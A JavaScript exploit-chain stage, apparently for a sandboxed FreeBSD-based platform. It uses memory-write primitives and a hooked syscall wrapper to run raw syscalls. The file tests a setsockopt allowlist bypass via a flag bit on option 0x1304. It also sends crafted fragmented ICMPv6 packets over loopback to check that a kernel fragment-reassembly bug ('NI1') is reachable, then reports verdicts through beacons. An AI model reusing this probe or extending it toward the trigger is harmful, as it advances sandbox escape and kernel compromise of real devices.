// NET REACH probe v2 (2026-12-05). v1 (net_reach.js) confirmed on 14.00: raw AF_INET6/AF_INET sockets
// open (N3), P2P types 10/6 open, IPv6 ::1 echo works; raw IPPROTO_FRAGMENT(44) is refused
// (EPROTONOSUPPORT), and TCP_FUNCTION_BLK is allowed even without the N5 bit.
//
// v2, NON-DESTRUCTIVE:
//   NI1-pre  ordinary (non-atomic) fragmented ICMPv6 echo to ::1 through the proto-0 raw socket:
//            payload = HBH(PadN, nxt=44) + fragment header + ICMPv6 piece. An echo reply with id 0x2222
//            proves a sandbox raw socket feeds frag6 reassembly over loopback. No second fragment
//            header, single-buffer packets: this is NOT the NI1 trigger.
//   N5       SOL_SOCKET 0x1304 (cap-62-gated unclamped rcvbuf) setsockopt on our own UDP socket,
//            plain vs optname|0x800000 (plain error + bit OK => allowlist bypass confirmed). Value 1 MiB.
// Beacons: NR2.

const SYS_SOCKET = 0x61;
const SYS_BIND = 0x68;
const SYS_SENDTO = 0x85;
const SYS_RECVFROM = 0x1d;
const SYS_SETSOCKOPT = 0x69;
const SYS_NANOSLEEP = 0xf0;
const NR2_PORT = 0x303b;
const NR2_SOCK_RAW = 3;
const NR2_MSG_DONTWAIT = 0x80;
const NR2_ICMPV6 = 58;

function nr2_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function nr2_errname(n) {
  const m = { '0': 'OK', '1': 'EPERM', '9': 'EBADF', '13': 'EACCES', '22': 'EINVAL', '35': 'EAGAIN', '42': 'ENOPROTOOPT', '43': 'EPROTONOSUPPORT', '55': 'ENOBUFS', '78': 'ENOSYS' };
  return m['' + n] || `errno=${n}`;
}

function nr2_cksum(msg) {
  let sum = 2 + ((msg.length >>> 16) & 0xffff) + (msg.length & 0xffff) + NR2_ICMPV6; // ::1 src+dst
  for (let i = 0; i < msg.length; i += 2) sum += (msg[i] << 8) | (i + 1 < msg.length ? msg[i + 1] : 0);
  while (sum > 0xffff) sum = (sum & 0xffff) + (sum >>> 16);
  return (~sum) & 0xffff;
}

function nr2_put(bytes) {
  const p = malloc(bytes.length);
  for (let i = 0; i < bytes.length; i++) write8(p + i, bytes[i]);
  return p;
}

let nr2 = null;

function poc_run() {
  const backing = native_context.stage.backing;
  const calls = [];
  const tests = [];
  let slot = 1;
  const push = (c) => { calls.push(c); return slot++; };

  const sa = malloc(16);
  write8(sa + 0, 16); write8(sa + 1, AF_INET);
  write8(sa + 2, (NR2_PORT >> 8) & 0xff); write8(sa + 3, NR2_PORT & 0xff);
  write8(sa + 4, 0x7f); write8(sa + 7, 0x01);
  const csock = nr2_syscall(SYS_SOCKET, [AF_INET, SOCK_DGRAM, 0]);
  csock.socket = true;
  push(csock);
  const cbind = nr2_syscall(SYS_BIND, [0, sa, 16]); cbind.fd = true;
  push(cbind);

  const test = (name, call) => {
    const scratch = malloc(8); write32(scratch, 0x5a5a5a5a);
    const cs = push(call);
    const errcall = { address: native_context.targets.errno_fn, args: [] };
    const send = nr2_syscall(SYS_SENDTO, [0, 0, 4, 0, sa, 16]); send.fd = true;
    errcall.forward = [{ to: send, arg: 1 }];
    push(errcall); push(send);
    const recv = nr2_syscall(SYS_RECVFROM, [0, scratch, 4, 0, 0, 0]); recv.fd = true;
    const rs = push(recv);
    tests.push({ name, cs, rs, scratch_off: scratch - backing });
    return call;
  };

  // --- N5: 0x1304 on our own UDP socket
  const udp = test('udp_sock', nr2_syscall(SYS_SOCKET, [AF_INET, SOCK_DGRAM, 0]));
  const val = malloc(8); write32(val, 0x100000);
  const s1 = test('so1304_plain', nr2_syscall(SYS_SETSOCKOPT, [0, SOL_SOCKET, 0x1304, val, 4]));
  const s2 = test('so1304_bit', nr2_syscall(SYS_SETSOCKOPT, [0, SOL_SOCKET, 0x801304, val, 4]));
  udp.forward = [{ to: s1, arg: 0 }, { to: s2, arg: 0 }];

  // --- NI1 reach: fragmented echo via the proto-0 (hop-by-hop) raw socket
  const raw = test('raw6_p0', nr2_syscall(SYS_SOCKET, [AF_INET6, NR2_SOCK_RAW, 0]));
  const icmp = test('raw6_icmp6', nr2_syscall(SYS_SOCKET, [AF_INET6, NR2_SOCK_RAW, NR2_ICMPV6]));

  const sin6 = malloc(28);
  write8(sin6 + 0, 28); write8(sin6 + 1, AF_INET6); write8(sin6 + 23, 1); // ::1

  const msg = new Array(32).fill(0);
  msg[0] = 128; msg[4] = 0x22; msg[5] = 0x22; msg[7] = 2;
  for (let i = 0; i < 24; i++) msg[8 + i] = 0x61 + (i % 26);
  const ck = nr2_cksum(msg);
  msg[2] = ck >> 8; msg[3] = ck & 0xff;

  const hbh = [44, 0, 1, 4, 0, 0, 0, 0]; // nxt=fragment, len 0 (8 bytes), PadN(4)
  const fid = 0x5eed0002;
  const fh = (off8, more) => {
    const ol = (off8 << 3) | (more ? 1 : 0);
    return [NR2_ICMPV6, 0, ol >> 8, ol & 0xff, (fid >>> 24) & 0xff, (fid >>> 16) & 0xff, (fid >>> 8) & 0xff, fid & 0xff];
  };
  const f1 = nr2_put(hbh.concat(fh(0, true), msg.slice(0, 16)));
  const f2 = nr2_put(hbh.concat(fh(2, false), msg.slice(16)));
  // control: unfragmented echo id 0x3333 through the same proto-0 socket (HBH -> ICMPv6)
  const cmsg = msg.slice();
  cmsg[4] = 0x33; cmsg[5] = 0x33; cmsg[2] = 0; cmsg[3] = 0;
  const cck = nr2_cksum(cmsg);
  cmsg[2] = cck >> 8; cmsg[3] = cck & 0xff;
  const c0 = nr2_put([NR2_ICMPV6, 0, 1, 4, 0, 0, 0, 0].concat(cmsg));

  const sendC = test('hbh_echo_send', nr2_syscall(SYS_SENDTO, [0, c0, 40, 0, sin6, 28]));
  const sendF1 = test('frag1_send', nr2_syscall(SYS_SENDTO, [0, f1, 32, 0, sin6, 28]));
  const sendF2 = test('frag2_send', nr2_syscall(SYS_SENDTO, [0, f2, 32, 0, sin6, 28]));
  raw.forward = [{ to: sendC, arg: 0 }, { to: sendF1, arg: 0 }, { to: sendF2, arg: 0 }];

  const ts = malloc(16); write64(ts, 0); write64(ts + 8, 150000000);
  push(nr2_syscall(SYS_NANOSLEEP, [ts, 0]));

  const recvs = [];
  const fwd = [];
  for (let i = 0; i < 8; i++) {
    const rb = malloc(128);
    const rc = nr2_syscall(SYS_RECVFROM, [0, rb, 128, NR2_MSG_DONTWAIT, 0, 0]);
    fwd.push({ to: rc, arg: 0 });
    recvs.push({ slot: push(rc), off: rb - backing });
  }
  icmp.forward = fwd;

  nr2 = { tests, recvs };
  return calls;
}

function nr2_res(i) { return stage_view.getInt32(RESULT_OFF + i * 8, true); }

function poc_main() {
  if (!nr2) { beacon('NR2', 'state missing'); flush_beacons(); return; }
  const out = {};
  for (const t of nr2.tests) {
    const ret = nr2_res(t.cs);
    const rr = nr2_res(t.rs);
    const e = stage_view.getUint32(t.scratch_off, true) >>> 0;
    const err = ret === -1 ? (rr === 4 ? nr2_errname(e) : `NO-CAPTURE(recv=${rr})`) : '-';
    out[t.name] = { ret, err };
    beacon('NR2', `${t.name}: ret=${ret} errno=${err}`);
  }
  flush_beacons();
  const seen = [];
  for (const r of nr2.recvs) {
    const n = nr2_res(r.slot);
    if (n <= 0) { seen.push(`${n}`); continue; }
    const type = stage_view.getUint8(r.off);
    const ident = (stage_view.getUint8(r.off + 4) << 8) | stage_view.getUint8(r.off + 5);
    seen.push(`${n}:t${type}/id${ident.toString(16)}`);
  }
  beacon('NR2', `icmp6 recv: ${seen.join(' ')}`);
  const has = (t, id) => seen.some((s) => s.includes(`t${t}/id${id}`));
  const p = out.so1304_plain, b = out.so1304_bit;
  beacon(
    'NR2',
    `VERDICT N5=${p.ret !== 0 && b.ret === 0 ? 'BYPASS' : `plain=${p.ret}/${p.err} bit=${b.ret}/${b.err}`} ` +
      `hbh_echo=${has(129, '3333') ? 'YES' : 'no'} frag_reassembly=${has(129, '2222') ? 'YES(NI1 reachable)' : 'no'}`,
  );
  flush_beacons();
}
